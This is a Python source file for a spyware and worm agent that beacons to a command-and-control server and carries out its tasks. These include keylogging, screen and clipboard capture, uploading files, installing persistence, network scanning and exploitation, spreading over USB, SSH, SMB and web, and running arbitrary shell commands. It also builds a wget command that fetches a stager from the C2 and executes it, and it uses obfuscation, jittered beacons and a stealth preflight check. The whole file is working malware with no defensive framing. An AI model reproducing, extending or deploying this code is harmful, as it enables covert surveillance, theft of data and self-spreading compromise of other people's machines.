#!/usr/bin/env python3
import os, sys, time, json, base64, random, threading, asyncio
import urllib.request, urllib.error

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from modules import (keylog, screen, clip, persist, spread_engine, sysinfo,
                     fileexfil, stealth, fast_engine, smart_engine,
                     zeroclick, exploit_http)

_C2_OBF = ""
SPY_KEY_OBF = ""

if _C2_OBF:
    try:
        C2 = stealth.deobf_str(_C2_OBF)
    except Exception:
        C2 = os.environ.get("SPY_C2", "http://127.0.0.1:8000").rstrip("/")
else:
    C2 = os.environ.get("SPY_C2", "http://127.0.0.1:8000").rstrip("/")

API_KEY = os.environ.get("SPY_API_KEY", "")
if not API_KEY and SPY_KEY_OBF:
    try:
        API_KEY = stealth.deobf_str(SPY_KEY_OBF)
    except Exception:
        pass

INTERVAL = int(os.environ.get("SPY_INTERVAL", "30"))
JITTER = float(os.environ.get("SPY_JITTER", "0.4"))
AGENT_ID = ""
ID_FILE = "/tmp/.syshelper.id"
PAYLOAD_PATH = os.path.abspath(sys.argv[0])


def _load_or_create_id():
    if os.path.exists(ID_FILE):
        try:
            saved = open(ID_FILE).read().strip()
            if saved:
                return saved
        except Exception:
            pass
    info = sysinfo.info()
    new_id = "%s-%s" % (
        info["host"],
        base64.b16encode(os.urandom(4)).decode().lower())
    try:
        with open(ID_FILE, "w") as f:
            f.write(new_id)
        os.chmod(ID_FILE, 0o600)
    except Exception:
        pass
    return new_id


def _deploy_cmd():
    if not C2:
        return "id"
    return ("wget -q {c2}/stager -O /tmp/.x && chmod +x /tmp/.x && "
            "/tmp/.x").format(c2=C2)


def _http(path, payload, timeout=15):
    data = json.dumps(payload).encode()
    headers = {"Content-Type": "application/json",
               "User-Agent": stealth.pick_ua()}
    if API_KEY:
        headers["X-API-Key"] = API_KEY
    req = urllib.request.Request(C2 + path, data=data, headers=headers)
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read().decode())


class Agent:
    def __init__(self):
        global AGENT_ID
        self.info = sysinfo.info()
        AGENT_ID = _load_or_create_id()
        self.interval = INTERVAL
        self.keylogger = None
        self._kl_running = False
        self.scanner = smart_engine.SmartEngine()
        self.worm = None
        self.kill = stealth.KillSwitch()
        self.payload_path = PAYLOAD_PATH

    def upload(self, name, data):
        if isinstance(data, str):
            data = data.encode()
        b64 = base64.b64encode(data).decode()
        try:
            _http("/upload", {"id": AGENT_ID, "name": name, "data": b64})
            return True
        except Exception:
            return False

    def handle(self, cmd):
        parts = cmd.strip().split(" ", 1)
        op = parts[0].lower()
        arg = parts[1].strip() if len(parts) > 1 else ""

        if op == "keylog":
            if arg == "start":
                if not self._kl_running:
                    self.keylogger = keylog.Keylogger(
                        lambda d: self.upload(
                            "kl_%d.txt" % int(time.time()), d))
                    self.keylogger.start()
                    self._kl_running = True
                return "keylog started (mode=%s)" % self.keylogger.mode()
            if arg == "stop":
                if self.keylogger:
                    self.keylogger.stop()
                self._kl_running = False
                return "stopped"
            if arg == "dump":
                if self.keylogger:
                    self.keylogger.flush()
                return "dumped"
            if arg == "mode":
                return self.keylogger.mode() if self.keylogger else "not running"

        if op == "screen":
            data = screen.capture()
            if data:
                self.upload("scr_%d.png" % int(time.time()), data)
                return "uploaded %d bytes" % len(data)
            return "fail"

        if op == "clip":
            return clip.get_clipboard() or "(empty)"

        if op == "sysinfo":
            return json.dumps(self.info)

        if op == "ls":
            return json.dumps(fileexfil.listdir(arg or os.path.expanduser("~")))

        if op == "cat":
            try:
                return open(arg, "rb").read(65536).decode("utf-8", "replace")
            except Exception as e:
                return "err: %s" % e

        if op == "download":
            try:
                data = open(arg, "rb").read()
                self.upload(os.path.basename(arg), data)
                return "uploaded %d bytes" % len(data)
            except Exception as e:
                return "err: %s" % e

        if op == "persist":
            return json.dumps(persist.install())

        if op == "scan":
            target = arg or "127.0.0.1/32"
            try:
                r = asyncio.run(self.scanner.scan_network(target))
                return json.dumps(r)[:30000]
            except Exception as e:
                return "err: %s" % e

        if op == "exploit":
            parts2 = arg.split(" ", 1)
            if len(parts2) < 2:
                return "usage: exploit <ip:port> <template>"
            hostport, template = parts2
            try:
                host, port = hostport.rsplit(":", 1)
                port = int(port)
            except Exception:
                return "bad target (expected ip:port)"
            finding = {"ip": host, "port": port,
                       "cves": [{"template": template}]}
            try:
                r = self.scanner.try_exploit(
                    finding, self.payload_path, deploy_cmd=_deploy_cmd())
                return json.dumps(r)
            except Exception as e:
                return "err: %s" % e

        if op == "spread":
            sp = arg.split(" ", 1)
            if not sp or not sp[0]:
                return "usage: spread <usb|ssh|smb|web> [args]"
            kind = sp[0]
            rest = sp[1] if len(sp) > 1 else ""
            if kind == "usb":
                return json.dumps(spread_engine.usb_spread(self.payload_path))
            if kind == "ssh":
                return json.dumps(spread_engine.ssh_spread(
                    rest.strip(), payload_path=self.payload_path))
            if kind == "smb":
                return json.dumps(spread_engine.smb_spread(
                    rest.strip(), payload_path=self.payload_path))
            if kind == "web":
                hp = rest.strip().split(":")
                host = hp[0]
                port = int(hp[1]) if len(hp) > 1 else 80
                findings = asyncio.run(self.scanner.scan_host(host, [port]))
                return json.dumps(spread_engine.web_spread(
                    host, port, findings, self.payload_path,
                    deploy_cmd=_deploy_cmd()))
            return "unknown spread kind"

        if op == "zeroclick":
            if arg == "start":
                if self.worm is None:
                    self.worm = zeroclick.ZeroClick(
                        AGENT_ID, payload_path=self.payload_path,
                        interval=int(os.environ.get(
                            "SPY_WORM_INTERVAL", "300")),
                        c2_url=C2)
                    self.worm.start()
                return "zeroclick started"
            if arg == "stop":
                if self.worm:
                    self.worm.close()
                    self.worm = None
                return "stopped"
            if arg == "stats":
                return json.dumps(self.worm.stats if self.worm else {})
            return "usage: zeroclick start|stop|stats"

        if op == "shell":
            import subprocess
            try:
                r = subprocess.run(arg, shell=True, capture_output=True,
                                   timeout=60)
                return (r.stdout + r.stderr).decode("utf-8", "replace")[:20000]
            except Exception as e:
                return "err: %s" % e

        if op == "sleep":
            try:
                self.interval = max(5, int(arg))
                return "interval=%d" % self.interval
            except Exception:
                return "bad int"

        if op == "kill":
            with open(self.kill.marker, "w") as f:
                f.write("1")
            return "kill switch armed"

        return "unknown: %s" % op

    def run(self):
        while True:
            if self.kill.active():
                return
            try:
                payload = dict(self.info)
                payload.update({"id": AGENT_ID, "interval": self.interval})
                resp = _http("/beacon", payload)
                if "interval" in resp:
                    self.interval = resp["interval"]
                for t in resp.get("tasks", []):
                    tid, cmd = t.get("tid"), t.get("cmd", "")
                    try:
                        out = self.handle(cmd)
                    except Exception as e:
                        out = "exc: %s" % e
                    try:
                        _http("/result", {"id": AGENT_ID, "tid": tid,
                                          "cmd": cmd, "out": str(out)})
                    except Exception:
                        pass
            except Exception:
                pass
            stealth.jitter_sleep(self.interval, JITTER)


def main():
    ok, reason = stealth.preflight()
    if not ok:
        sys.exit(0)
    Agent().run()


if __name__ == "__main__":
    main()
